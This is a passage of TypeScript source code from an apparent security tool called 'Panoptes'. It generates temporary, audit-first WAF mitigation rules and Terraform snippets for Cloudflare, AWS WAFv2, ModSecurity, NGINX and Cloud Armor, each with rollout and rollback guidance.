      ? `(${scopePrefix.join(' and ')} and ${spec.wirefilterCondition})`
      : spec.wirefilterCondition;
  const auditAction = 'log';
  const enforceAction = spec.cloudflareEnforceAction;
  const hclName = escapeHclString(ruleName);
  const hclExpr = escapeHclString(coreExpr);
  const hclDesc = escapeHclString(
    `[TEMPORARY MITIGATION TTL ${ttlDays}d] ${ATTACK_CLASS_METADATA[attackClass].label} (${targetScope})`
  );
  const phase = spec.isRateLimit ? 'http_ratelimit' : 'http_request_firewall_custom';
  const rateLimitBlock = spec.isRateLimit
    ? [
        '    ratelimit {',
        '      characteristics     = ["ip.src"]',
        '      period              = 60',
        '      requests_per_period = 20',
        '      mitigation_timeout  = 600',
        '    }',
      ].join('\n')
    : '';

  const terraformSnippet = [
    `resource "cloudflare_ruleset" "${hclName.replace(/[^A-Za-z0-9_]/g, '_')}" {`,
    '  zone_id     = var.cloudflare_zone_id',
    `  name        = "${hclName}"`,
    `  description = "${hclDesc}"`,
    '  kind        = "zone"',
    `  phase       = "${phase}"`,
    '',
    '  rules {',
    `    action      = "${auditAction}" # Audit-first staging; change to "${enforceAction}" after 24-72h review`,
    `    expression  = "${hclExpr}"`,
    `    description = "${hclDesc}"`,
    '    enabled     = true',
    ...(rateLimitBlock ? [rateLimitBlock] : []),
    '  }',
    '}',
  ].join('\n');

  return {
    provider: 'cloudflare',
    provider_label: 'Cloudflare Ruleset Engine',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: coreExpr,
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: coreExpr,
    enforce_expression: coreExpr,
    terraform_snippet: terraformSnippet,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [...coverageGaps],
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Revert the Cloudflare Ruleset rule action from enforce back to "log" or set enabled = false in Terraform/Dashboard immediately.',
    recommended_ttl_days: ttlDays,
  };
}

function serializeAwsFieldToMatchToHcl(
  fieldToMatch: Record<string, unknown>,
  indentSpaces: number
): string[] {
  const pad = ' '.repeat(indentSpaces);
  const inner = ' '.repeat(indentSpaces + 2);
  const deep = ' '.repeat(indentSpaces + 4);
  const lines: string[] = [`${pad}field_to_match {`];

  if ('QueryString' in fieldToMatch) {
    lines.push(`${inner}query_string {}`);
  } else if ('UriPath' in fieldToMatch) {
    lines.push(`${inner}uri_path {}`);
  } else if ('Method' in fieldToMatch) {
    lines.push(`${inner}method {}`);
  } else if ('AllQueryArguments' in fieldToMatch) {
    lines.push(`${inner}all_query_arguments {}`);
  } else if (
    'SingleQueryArgument' in fieldToMatch &&
    fieldToMatch['SingleQueryArgument'] &&
    typeof fieldToMatch['SingleQueryArgument'] === 'object'
  ) {
    const rawName = (fieldToMatch['SingleQueryArgument'] as Record<string, unknown>)['Name'];
    const name = typeof rawName === 'string' ? rawName : '';
    lines.push(
      `${inner}single_query_argument {`,
      `${deep}name = "${escapeHclString(name)}"`,
      `${inner}}`
    );
  } else if (
    'SingleHeader' in fieldToMatch &&
    fieldToMatch['SingleHeader'] &&
    typeof fieldToMatch['SingleHeader'] === 'object'
  ) {
    const rawName = (fieldToMatch['SingleHeader'] as Record<string, unknown>)['Name'];
    const name = typeof rawName === 'string' ? rawName : '';
    lines.push(`${inner}single_header {`, `${deep}name = "${escapeHclString(name)}"`, `${inner}}`);
  } else if ('Body' in fieldToMatch) {
    const bodyObj =
      fieldToMatch['Body'] && typeof fieldToMatch['Body'] === 'object'
        ? (fieldToMatch['Body'] as Record<string, unknown>)
        : {};
    const oversize = bodyObj['OversizeHandling'];
    if (typeof oversize === 'string' && oversize.length > 0) {
      lines.push(
        `${inner}body {`,
        `${deep}oversize_handling = "${escapeHclString(oversize)}"`,
        `${inner}}`
      );
    } else {
      lines.push(`${inner}body {}`);
    }
  }

  lines.push(`${pad}}`);
  return lines;
}

function serializeAwsTextTransformationsToHcl(transforms: unknown, indentSpaces: number): string[] {
  if (!Array.isArray(transforms)) return [];
  const pad = ' '.repeat(indentSpaces);
  const inner = ' '.repeat(indentSpaces + 2);
  const lines: string[] = [];
  for (const item of transforms) {
    if (!item || typeof item !== 'object') continue;
    const obj = item as Record<string, unknown>;
    const priority = typeof obj['Priority'] === 'number' ? obj['Priority'] : 0;
    const type = typeof obj['Type'] === 'string' ? obj['Type'] : 'NONE';
    lines.push(
      `${pad}text_transformation {`,
      `${inner}priority = ${priority}`,
      `${inner}type     = "${escapeHclString(type)}"`,
      `${pad}}`
    );
  }
  return lines;
}

function serializeAwsStatementToHcl(
  statement: Record<string, unknown>,
  indentSpaces: number
): string[] {
  const pad = ' '.repeat(indentSpaces);
  const inner = ' '.repeat(indentSpaces + 2);

  if (statement['AndStatement'] && typeof statement['AndStatement'] === 'object') {
    const stmts = (statement['AndStatement'] as Record<string, unknown>)['Statements'];
    const children = Array.isArray(stmts) ? stmts : [];
    const lines: string[] = [`${pad}and_statement {`];
    for (const child of children) {
      if (!child || typeof child !== 'object' || Array.isArray(child)) continue;
      lines.push(
        `${inner}statement {`,
        ...serializeAwsStatementToHcl(child as Record<string, unknown>, indentSpaces + 4),
        `${inner}}`
      );
    }
    lines.push(`${pad}}`);
    return lines;
  }

  if (statement['OrStatement'] && typeof statement['OrStatement'] === 'object') {
    const stmts = (statement['OrStatement'] as Record<string, unknown>)['Statements'];
    const children = Array.isArray(stmts) ? stmts : [];
    const lines: string[] = [`${pad}or_statement {`];
    for (const child of children) {
      if (!child || typeof child !== 'object' || Array.isArray(child)) continue;
      lines.push(
        `${inner}statement {`,
        ...serializeAwsStatementToHcl(child as Record<string, unknown>, indentSpaces + 4),
        `${inner}}`
      );
    }
    lines.push(`${pad}}`);
    return lines;
  }

  if (statement['NotStatement'] && typeof statement['NotStatement'] === 'object') {
    const child = (statement['NotStatement'] as Record<string, unknown>)['Statement'];
    const lines: string[] = [`${pad}not_statement {`];
    if (child && typeof child === 'object' && !Array.isArray(child)) {
      lines.push(
        `${inner}statement {`,
        ...serializeAwsStatementToHcl(child as Record<string, unknown>, indentSpaces + 4),
        `${inner}}`
      );
    }
    lines.push(`${pad}}`);
    return lines;
  }

  if (statement['RateBasedStatement'] && typeof statement['RateBasedStatement'] === 'object') {
    const node = statement['RateBasedStatement'] as Record<string, unknown>;
    const limit = typeof node['Limit'] === 'number' ? node['Limit'] : 100;
    const windowSec =
      typeof node['EvaluationWindowSec'] === 'number' ? node['EvaluationWindowSec'] : undefined;
    const aggKey = typeof node['AggregateKeyType'] === 'string' ? node['AggregateKeyType'] : 'IP';
    const lines: string[] = [
      `${pad}rate_based_statement {`,
      `${inner}limit                 = ${limit}`,
      ...(windowSec !== undefined ? [`${inner}evaluation_window_sec = ${windowSec}`] : []),
      `${inner}aggregate_key_type    = "${escapeHclString(aggKey)}"`,
    ];
    const scopeDown = node['ScopeDownStatement'];
    if (scopeDown && typeof scopeDown === 'object' && !Array.isArray(scopeDown)) {
      lines.push(
        `${inner}scope_down_statement {`,
        ...serializeAwsStatementToHcl(scopeDown as Record<string, unknown>, indentSpaces + 4),
        `${inner}}`
      );
    }
    lines.push(`${pad}}`);
    return lines;
  }

  if (statement['ByteMatchStatement'] && typeof statement['ByteMatchStatement'] === 'object') {
    const node = statement['ByteMatchStatement'] as Record<string, unknown>;
    const searchString = typeof node['SearchString'] === 'string' ? node['SearchString'] : '';
    const constraint =
      typeof node['PositionalConstraint'] === 'string' ? node['PositionalConstraint'] : 'EXACTLY';
    const ftm =
      node['FieldToMatch'] && typeof node['FieldToMatch'] === 'object'
        ? (node['FieldToMatch'] as Record<string, unknown>)
        : {};
    return [
      `${pad}byte_match_statement {`,
      `${inner}search_string         = "${escapeHclString(searchString)}"`,
      `${inner}positional_constraint = "${escapeHclString(constraint)}"`,
      ...serializeAwsFieldToMatchToHcl(ftm, indentSpaces + 2),
      ...serializeAwsTextTransformationsToHcl(node['TextTransformations'], indentSpaces + 2),
      `${pad}}`,
    ];
  }

  if (statement['RegexMatchStatement'] && typeof statement['RegexMatchStatement'] === 'object') {
    const node = statement['RegexMatchStatement'] as Record<string, unknown>;
    const regexString = typeof node['RegexString'] === 'string' ? node['RegexString'] : '';
    const ftm =
      node['FieldToMatch'] && typeof node['FieldToMatch'] === 'object'
        ? (node['FieldToMatch'] as Record<string, unknown>)
        : {};
    return [
      `${pad}regex_match_statement {`,
      `${inner}regex_string = "${escapeHclString(regexString)}"`,
      ...serializeAwsFieldToMatchToHcl(ftm, indentSpaces + 2),
      ...serializeAwsTextTransformationsToHcl(node['TextTransformations'], indentSpaces + 2),
      `${pad}}`,
    ];
  }

  if (
    statement['SizeConstraintStatement'] &&
    typeof statement['SizeConstraintStatement'] === 'object'
  ) {
    const node = statement['SizeConstraintStatement'] as Record<string, unknown>;
    const op = typeof node['ComparisonOperator'] === 'string' ? node['ComparisonOperator'] : 'GT';
    const size = typeof node['Size'] === 'number' ? node['Size'] : 0;
    const ftm =
      node['FieldToMatch'] && typeof node['FieldToMatch'] === 'object'
        ? (node['FieldToMatch'] as Record<string, unknown>)
        : {};
    return [
      `${pad}size_constraint_statement {`,
      `${inner}comparison_operator = "${escapeHclString(op)}"`,
      `${inner}size                = ${size}`,
      ...serializeAwsFieldToMatchToHcl(ftm, indentSpaces + 2),
      ...serializeAwsTextTransformationsToHcl(node['TextTransformations'], indentSpaces + 2),
      `${pad}}`,
    ];
  }

  if (statement['SqliMatchStatement'] && typeof statement['SqliMatchStatement'] === 'object') {
    const node = statement['SqliMatchStatement'] as Record<string, unknown>;
    const ftm =
      node['FieldToMatch'] && typeof node['FieldToMatch'] === 'object'
        ? (node['FieldToMatch'] as Record<string, unknown>)
        : {};
    return [
      `${pad}sqli_match_statement {`,
      ...serializeAwsFieldToMatchToHcl(ftm, indentSpaces + 2),
      ...serializeAwsTextTransformationsToHcl(node['TextTransformations'], indentSpaces + 2),
      `${pad}}`,
    ];
  }

  if (statement['XssMatchStatement'] && typeof statement['XssMatchStatement'] === 'object') {
    const node = statement['XssMatchStatement'] as Record<string, unknown>;
    const ftm =
      node['FieldToMatch'] && typeof node['FieldToMatch'] === 'object'
        ? (node['FieldToMatch'] as Record<string, unknown>)
        : {};
    return [
      `${pad}xss_match_statement {`,
      ...serializeAwsFieldToMatchToHcl(ftm, indentSpaces + 2),
      ...serializeAwsTextTransformationsToHcl(node['TextTransformations'], indentSpaces + 2),
      `${pad}}`,
    ];
  }

  throw new Error(
    `Unsupported AWS WAFv2 statement shape for Terraform HCL serialization: ${Object.keys(statement).join(', ')}`
  );
}

function buildAwsWafRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('aws_waf', attackClass, context);
  const metricName = ruleName.replace(/[^A-Za-z0-9]/g, '').slice(0, 64) || 'PanoptesTempMitigation';

  const auditRuleObj = {
    Name: ruleName,
    Priority: 10,
    Statement: spec.awsStatement,
    Action: { Count: {} },
    VisibilityConfig: {
      SampledRequestsEnabled: true,
      CloudWatchMetricsEnabled: true,
      MetricName: metricName,
    },
  };

  const enforceActionObj =
    spec.awsEnforceAction === 'Challenge' ? { Challenge: {} } : { Block: {} };
  const enforceRuleObj = {
    ...auditRuleObj,
    Action: enforceActionObj,
  };

  const auditJson = JSON.stringify(auditRuleObj, null, 2);
  const enforceJson = JSON.stringify(enforceRuleObj, null, 2);
  const hclName = escapeHclString(ruleName);
  const hclMetric = escapeHclString(metricName);
  const hclDesc = escapeHclString(
    `[TEMPORARY MITIGATION TTL ${ttlDays}d] ${ATTACK_CLASS_METADATA[attackClass].label}`
  );
  const hclEnforceBlock = spec.awsEnforceAction === 'Challenge' ? 'challenge {}' : 'block {}';
  const statementLines = serializeAwsStatementToHcl(spec.awsStatement, 6);

  const terraformSnippet = [
    `resource "aws_wafv2_web_acl" "${hclName.replace(/[^A-Za-z0-9_]/g, '_')}" {`,
    `  name        = "${hclName}"`,
    `  description = "${hclDesc}"`,
    '  scope       = "REGIONAL"',
    '',
    '  default_action {',
    '    allow {}',
    '  }',
    '',
    '  rule {',
    `    name     = "${hclName}"`,
    '    priority = 10',
    '',
    '    action {',
    `      count {} # Audit-first staging; replace with ${hclEnforceBlock} after 24-72h CloudWatch review`,
    '    }',
    '',
    '    statement {',
    ...statementLines,
    '    }',
    '',
    '    visibility_config {',
    '      cloudwatch_metrics_enabled = true',
    `      metric_name                = "${hclMetric}"`,
    '      sampled_requests_enabled   = true',
    '    }',
    '  }',
    '',
    '  visibility_config {',
    '    cloudwatch_metrics_enabled = true',
    `    metric_name                = "${hclMetric}Acl"`,
    '    sampled_requests_enabled   = true',
    '  }',
    '}',
  ].join('\n');

  const auditAction = 'count';
  const enforceAction = spec.awsEnforceAction.toLowerCase();

  return {
    provider: 'aws_waf',
    provider_label: 'AWS WAFv2',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: JSON.stringify(spec.awsStatement, null, 2),
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: auditJson,
    enforce_expression: enforceJson,
    terraform_snippet: terraformSnippet,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [...coverageGaps],
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Switch the AWS WAFv2 rule Action back to { "Count": {} } (or remove the rule block from aws_wafv2_web_acl) and apply immediately.',
    recommended_ttl_days: ttlDays,
  };
}

interface ModSecChainLink {
  readonly variable: string;
  readonly operator: string;
  readonly transforms: string;
}

function buildModSecurityRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  findingRuleId: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number,
  reservedModSecIds: Set<number>
): WafProviderRule {
  const ruleName = buildRuleName('modsecurity', attackClass, context);
  const secRuleId = allocateModSecurityRuleId(
    attackClass,
    findingRuleId,
    targetScope,
    reservedModSecIds
  );
  const msg = escapeModSecurityLiteral(
    `Panoptes temporary mitigation (${attackClass}, TTL ${ttlDays}d)`
  );
  const enforceActionSpec = spec.isRateLimit
    ? 'deny,status:429,log,auditlog'
    : 'deny,status:403,log,auditlog';
  const auditActionSpec = 'log,auditlog,pass';

  // Build scope-enforcing leading chain links (host, HTTP method, route path).
  const scopeLinks: ModSecChainLink[] = [];
  if (context.hostname) {
    scopeLinks.push({
      variable: 'REQUEST_HEADERS:Host',
      operator: `@rx ^${escapeModSecurityRegex(context.hostname.toLowerCase())}(?::[0-9]+)?$`,
      transforms: 't:none,t:lowercase',
    });
  }
  if (context.http_method) {
    scopeLinks.push({
      variable: 'REQUEST_METHOD',
      operator: `@streq ${escapeModSecurityLiteral(context.http_method)}`,
      transforms: 't:none',
    });
  }

  if (spec.isRateLimit) {
    const trackRuleId = allocateModSecurityRuleId(
      attackClass,
      `${findingRuleId}:rate-track`,
      targetScope,
      reservedModSecIds
    );
    const rateCounterVar = `panoptes_rl_${secRuleId}`;
    const rateThreshold = 20;
    const rateWindowSec = 60;
    const routeLink: ModSecChainLink = {
      variable: spec.modsecVariable,
      operator: spec.modsecOperator,
      transforms: spec.modsecTransforms,
    };
    const matchLinks: ModSecChainLink[] = [...scopeLinks, routeLink];

    const renderChain = (
      id: number,
      starterActions: string,
      links: readonly ModSecChainLink[],
      finalExtraActions?: string
    ): string => {
      if (links.length === 1) {
        const only = links[0]!;
        const extra = finalExtraActions ? `,${finalExtraActions}` : '';
        return `SecRule ${only.variable} "${only.operator}" "id:${id},phase:1,${starterActions},${only.transforms}${extra},tag:'panoptes-temp-mitigation'"`;
      }
      const first = links[0]!;
      const lines: string[] = [
        `SecRule ${first.variable} "${first.operator}" "id:${id},phase:1,${starterActions},chain,${first.transforms},tag:'panoptes-temp-mitigation'"`,
      ];
      for (let i = 1; i < links.length - 1; i += 1) {
        const mid = links[i]!;
        lines.push(`  SecRule ${mid.variable} "${mid.operator}" "chain,${mid.transforms}"`);
      }
      const last = links[links.length - 1]!;
      const extra = finalExtraActions ? `,${finalExtraActions}` : '';
      lines.push(`  SecRule ${last.variable} "${last.operator}" "${last.transforms}${extra}"`);
      return lines.join('\n');
    };

    // Rule 1: Initialize per-client IP state and increment bounded 60s counter without denying.
    const trackRule = renderChain(
      trackRuleId,
      'nolog,pass,initcol:ip=%{REMOTE_ADDR}',
      matchLinks,
      `setvar:ip.${rateCounterVar}=+1,expirevar:ip.${rateCounterVar}=${rateWindowSec}`
    );

    const makeRateThresholdRule = (modeActions: string): string => {
      const thresholdLinks: ModSecChainLink[] = [
        ...matchLinks,
        {
          variable: `IP:${rateCounterVar}`,
          operator: `@gt ${rateThreshold}`,
          transforms: 't:none',
        },
      ];
      const first = thresholdLinks[0]!;
      const lines: string[] = [
        `SecRule ${first.variable} "${first.operator}" "id:${secRuleId},phase:1,${modeActions},chain,${first.transforms},tag:'panoptes-temp-mitigation',msg:'${msg}'"`,
      ];
      for (let i = 1; i < thresholdLinks.length - 1; i += 1) {
        const mid = thresholdLinks[i]!;
        lines.push(`  SecRule ${mid.variable} "${mid.operator}" "chain,${mid.transforms}"`);
      }
      const last = thresholdLinks[thresholdLinks.length - 1]!;
      lines.push(`  SecRule ${last.variable} "${last.operator}" "${last.transforms}"`);
      return [trackRule, ...lines].join('\n');
    };

    const auditExpression = makeRateThresholdRule(auditActionSpec);
    const enforceExpression = makeRateThresholdRule(enforceActionSpec);

    return {
      provider: 'modsecurity',
      provider_label: 'ModSecurity / OWASP CRS',
      mitigation_kind: mitigationKind,
      rule_name: ruleName,
      target_scope: targetScope,
      core_expression: `IP:${rateCounterVar} "@gt ${rateThreshold}" (${rateWindowSec}s per-IP window on ${spec.modsecVariable} "${spec.modsecOperator}")`,
      audit_action: auditActionSpec,
      enforce_action: enforceActionSpec,
      audit_expression: auditExpression,
      enforce_expression: enforceExpression,
      terraform_snippet: null,
      modsecurity_rule_id: secRuleId,
      false_positive_risk: fpRisk,
      false_positive_notes: [...fpNotes],
      coverage_gaps: [...coverageGaps],
      rollout_steps: buildRolloutSteps(auditActionSpec, enforceActionSpec, ttlDays),
      rollback_guidance: `Revert ModSecurity rate-limit rules id:${trackRuleId} and id:${secRuleId} from deny back to log,auditlog,pass (or comment out the include) and reload the proxy.`,
      recommended_ttl_days: ttlDays,
    };
  }

  const makeRule = (modeActions: string): string => {
    const chainLinks: ModSecChainLink[] = [...scopeLinks];
    if (context.route_path && attackClass !== 'sensitive_endpoint_exposure') {
      const escapedRoute = escapeModSecurityLiteral(context.route_path.toLowerCase());
      chainLinks.push({
        variable: 'REQUEST_URI',
        operator: `@beginsWith ${escapedRoute}`,
        transforms: 't:none,t:urlDecodeUni,t:lowercase',
      });
    }
    if (spec.modsecPreChain) {
      chainLinks.push(spec.modsecPreChain);
    }
    if (chainLinks.length > 0) {
      const first = chainLinks[0]!;
      const lines = [
        `SecRule ${first.variable} "${first.operator}" "id:${secRuleId},phase:${spec.modsecPhase},${modeActions},chain,${first.transforms},tag:'panoptes-temp-mitigation',msg:'${msg}'"`,
      ];
      for (let i = 1; i < chainLinks.length; i += 1) {
        const mid = chainLinks[i]!;
        lines.push(`  SecRule ${mid.variable} "${mid.operator}" "chain,${mid.transforms}"`);
      }
      lines.push(
        `  SecRule ${spec.modsecVariable} "${spec.modsecOperator}" "${spec.modsecTransforms}"`
      );
      return lines.join('\n');
    }
    return `SecRule ${spec.modsecVariable} "${spec.modsecOperator}" "id:${secRuleId},phase:${spec.modsecPhase},${modeActions},${spec.modsecTransforms},tag:'panoptes-temp-mitigation',msg:'${msg}'"`;
  };

  const auditExpression = makeRule(auditActionSpec);
  const enforceExpression = makeRule(enforceActionSpec);

  return {
    provider: 'modsecurity',
    provider_label: 'ModSecurity / OWASP CRS',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: `${spec.modsecVariable} "${spec.modsecOperator}"`,
    audit_action: auditActionSpec,
    enforce_action: enforceActionSpec,
    audit_expression: auditExpression,
    enforce_expression: enforceExpression,
    terraform_snippet: null,
    modsecurity_rule_id: secRuleId,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [...coverageGaps],
    rollout_steps: buildRolloutSteps(auditActionSpec, enforceActionSpec, ttlDays),
    rollback_guidance: `Revert ModSecurity rule id:${secRuleId} from deny back to log,auditlog,pass (or comment out the include) and reload the proxy.`,
    recommended_ttl_days: ttlDays,
  };
}

function buildNginxRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('nginx', attackClass, context);
  const slug = ATTACK_CLASS_METADATA[attackClass].shortSlug;
  const routePrefix = context.route_path ? escapeNginxLiteral(context.route_path) : '/';
  const zoneName = `panoptes_temp_${slug.replace(/[^a-z0-9]/g, '_')}`;
  const nginxHost = context.hostname ? escapeNginxLiteral(context.hostname.toLowerCase()) : null;
  const nginxMethod = context.http_method
    ? escapeNginxLiteral(context.http_method.toUpperCase())
    : null;

  const buildScopedBlock = (
    locationHeader: string,
    conditions: ReadonlyArray<{ readonly flag: string; readonly expr: string }>,
    actionLine: string,
    modeComment: string
  ): string => {
    if (conditions.length === 0) {
      return [
        modeComment,
        `${locationHeader} {`,
        `  ${actionLine}`,
        ...(actionLine === 'return 403;' ? [] : ['  proxy_pass http://app_upstream;']),
        '}',
      ].join('\n');
    }
    if (conditions.length === 1) {
      return [
        modeComment,
        `${locationHeader} {`,
        `  if (${conditions[0]!.expr}) {`,
        `    ${actionLine}`,
        '  }',
        '  proxy_pass http://app_upstream;',
        '}',
      ].join('\n');
    }
    const expectedFlags = conditions.map((c) => c.flag).join('');
    return [
      modeComment,
      `${locationHeader} {`,
      '  set $panoptes_match "";',
      ...conditions.map(
        (c) => `  if (${c.expr}) { set $panoptes_match "\${panoptes_match}${c.flag}"; }`
      ),
      `  if ($panoptes_match = "${expectedFlags}") {`,
      `    ${actionLine}`,
      '  }',
      '  proxy_pass http://app_upstream;',
      '}',
    ].join('\n');
  };

  const scopeConditions: Array<{ readonly flag: string; readonly expr: string }> = [];
  if (nginxHost) {
    scopeConditions.push({ flag: 'H', expr: `$host = "${nginxHost}"` });
  }
  if (nginxMethod) {
    scopeConditions.push({ flag: 'M', expr: `$request_method = "${nginxMethod}"` });
  }

  let auditExpr: string;
  let enforceExpr: string;
  let auditAction: string;
  let enforceAction: string;

  if (spec.isRateLimit) {
    auditAction = 'limit_req_dry_run on';
    enforceAction = 'limit_req_status 429';
    const usesScopedKey = scopeConditions.length > 0;
    const zoneKeyVar = usesScopedKey ? '$panoptes_rl_key' : '$binary_remote_addr';
    const scopeKeyLines = usesScopedKey
      ? [
          '  set $panoptes_rl_scope "";',
          ...scopeConditions.map(
            (c) => `  if (${c.expr}) { set $panoptes_rl_scope "\${panoptes_rl_scope}${c.flag}"; }`
          ),
          '  set $panoptes_rl_key "";',
          `  if ($panoptes_rl_scope = "${scopeConditions.map((c) => c.flag).join('')}") { set $panoptes_rl_key $binary_remote_addr; }`,
        ]
      : [];
    auditExpr = [
      `# Temporary mitigation (TTL ${ttlDays}d) - audit/dry-run mode`,
      `# Define in http {}: limit_req_zone ${zoneKeyVar} zone=${zoneName}:10m rate=20r/m;`,
      `location ^~ ${routePrefix} {`,
      ...scopeKeyLines,
      `  limit_req zone=${zoneName} burst=10 nodelay;`,
      '  limit_req_dry_run on;',
      `  add_header X-Panoptes-Mitigation-Audit "${slug}" always;`,
      '  proxy_pass http://app_upstream;',
      '}',
    ].join('\n');
    enforceExpr = [
      `# Temporary mitigation (TTL ${ttlDays}d) - enforcing mode`,
      `# Define in http {}: limit_req_zone ${zoneKeyVar} zone=${zoneName}:10m rate=20r/m;`,
      `location ^~ ${routePrefix} {`,
      ...scopeKeyLines,
      `  limit_req zone=${zoneName} burst=10 nodelay;`,
      '  limit_req_status 429;',
      '  proxy_pass http://app_upstream;',
      '}',
    ].join('\n');
  } else if (attackClass === 'sensitive_endpoint_exposure') {
    auditAction = 'audit_header';
    enforceAction = 'return 403';
    const matcher = context.route_path
      ? `location ^~ ${routePrefix}`
      : `location ~* "${spec.nginxRegexPattern}"`;
    auditExpr = buildScopedBlock(
      matcher,
      scopeConditions,
      `add_header X-Panoptes-Mitigation-Audit "${slug}" always;`,
      `# Temporary mitigation (TTL ${ttlDays}d) - audit header mode`
    );
    enforceExpr = buildScopedBlock(
      matcher,
      scopeConditions,
      'return 403;',
      `# Temporary mitigation (TTL ${ttlDays}d) - enforcing 403 block`
    );
  } else if (spec.nginxTargetVar === '$http_header' && spec.nginxHeaderVar) {
    auditAction = 'audit_header';
    enforceAction = 'return 403';
    const nginxVar = `$http_${escapeNginxLiteral(spec.nginxHeaderVar).toLowerCase()}`;
    if (attackClass === 'cors_csrf_guard') {
      const csrfConditions: Array<{ readonly flag: string; readonly expr: string }> = [
        ...scopeConditions,
        { flag: 'W', expr: '$request_method ~* "^(POST|PUT|PATCH|DELETE)$"' },
        { flag: 'P', expr: `${nginxVar} != ""` },
        { flag: 'O', expr: `${nginxVar} !~* "${spec.nginxRegexPattern}"` },
      ];
      auditExpr = buildScopedBlock(
        `location ^~ ${routePrefix}`,
        csrfConditions,
        `add_header X-Panoptes-Mitigation-Audit "${slug}" always;`,
        `# Temporary mitigation (TTL ${ttlDays}d) - audit header mode`
      );
      enforceExpr = buildScopedBlock(
        `location ^~ ${routePrefix}`,
        csrfConditions,
        'return 403;',
        `# Temporary mitigation (TTL ${ttlDays}d) - enforcing 403 block`
      );
    } else {
      const headerConditions = [
        ...scopeConditions,
        { flag: 'S', expr: `${nginxVar} ~* "${spec.nginxRegexPattern}"` },
      ];
      auditExpr = buildScopedBlock(
        `location ^~ ${routePrefix}`,
        headerConditions,
        `add_header X-Panoptes-Mitigation-Audit "${slug}" always;`,
        `# Temporary mitigation (TTL ${ttlDays}d) - audit header mode`
      );
      enforceExpr = buildScopedBlock(
        `location ^~ ${routePrefix}`,
        headerConditions,
        'return 403;',
        `# Temporary mitigation (TTL ${ttlDays}d) - enforcing 403 block`
      );
    }
  } else {
    auditAction = 'audit_header';
    enforceAction = 'return 403';
    const targetVar = spec.nginxTargetVar === '$args' ? '$args' : '$request_uri';
    const payloadConditions = [
      ...scopeConditions,
      { flag: 'S', expr: `${targetVar} ~* "${spec.nginxRegexPattern}"` },
    ];
    auditExpr = buildScopedBlock(
      `location ^~ ${routePrefix}`,
      payloadConditions,
      `add_header X-Panoptes-Mitigation-Audit "${slug}" always;`,
      `# Temporary mitigation (TTL ${ttlDays}d) - audit header mode`
    );
    enforceExpr = buildScopedBlock(
      `location ^~ ${routePrefix}`,
      payloadConditions,
      'return 403;',
      `# Temporary mitigation (TTL ${ttlDays}d) - enforcing 403 block`
    );
  }

  return {
    provider: 'nginx',
    provider_label: 'NGINX Edge / Reverse Proxy',
    mitigation_kind: mitigationKind,
    rule_name: ruleName,
    target_scope: targetScope,
    core_expression: `${routePrefix} :: ${spec.nginxConditionDescription}`,
    audit_action: auditAction,
    enforce_action: enforceAction,
    audit_expression: auditExpr,
    enforce_expression: enforceExpr,
    terraform_snippet: null,
    modsecurity_rule_id: null,
    false_positive_risk: fpRisk,
    false_positive_notes: [...fpNotes],
    coverage_gaps: [...coverageGaps],
    rollout_steps: buildRolloutSteps(auditAction, enforceAction, ttlDays),
    rollback_guidance:
      'Restore the previous NGINX location block (or switch back to audit header / limit_req_dry_run on), validate with `nginx -t`, and reload with `nginx -s reload`.',
    recommended_ttl_days: ttlDays,
  };
}

function buildCloudArmorRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('cloud_armor', attackClass, context);
  const scopePrefix = buildCelScopePrefix(context);
  const celExpr =
    scopePrefix.length > 0
      ? `${scopePrefix.join(' && ')} && (${spec.celCondition})`
      : spec.celCondition;
  const auditAction = 'preview: true';
  const enforceAction = spec.isRateLimit ? 'throttle (429)' : 'deny(403)';
  const yamlAction = spec.isRateLimit ? 'throttle' : 'deny(403)';

  const yamlCel = escapeYamlDoubleQuotedString(celExpr);
  const yamlRateLimitLines: string[] = spec.isRateLimit
    ? [
        'rateLimitOptions:',
        '  conformAction: allow',
        '  exceedAction: "deny(429)"',
        '  enforceOnKey: IP',
        '  rateLimitThreshold:',
        '    count: 20',
        '    intervalSec: 60',
      ]
    : [];
  const auditExpr = [
    `# Temporary mitigation (TTL ${ttlDays}d) - preview/audit mode`,
    'priority: 1000',
    `action: "${yamlAction}"`,
    'preview: true',
    'match:',
    '  expr:',
    `    expression: "${yamlCel}"`,
    ...yamlRateLimitLines,
  ].join('\n');

  const enforceExpr = [
    `# Temporary mitigation (TTL ${ttlDays}d) - enforcing mode`,
    'priority: 1000',
    `action: "${yamlAction}"`,
    'preview: false',
    'match:',
    '  expr:',
    `    expression: "${yamlCel}"`,
    ...yamlRateLimitLines,
  ].join('\n');

  const hclName = escapeHclString(ruleName);
  const hclCel = escapeHclString(celExpr);
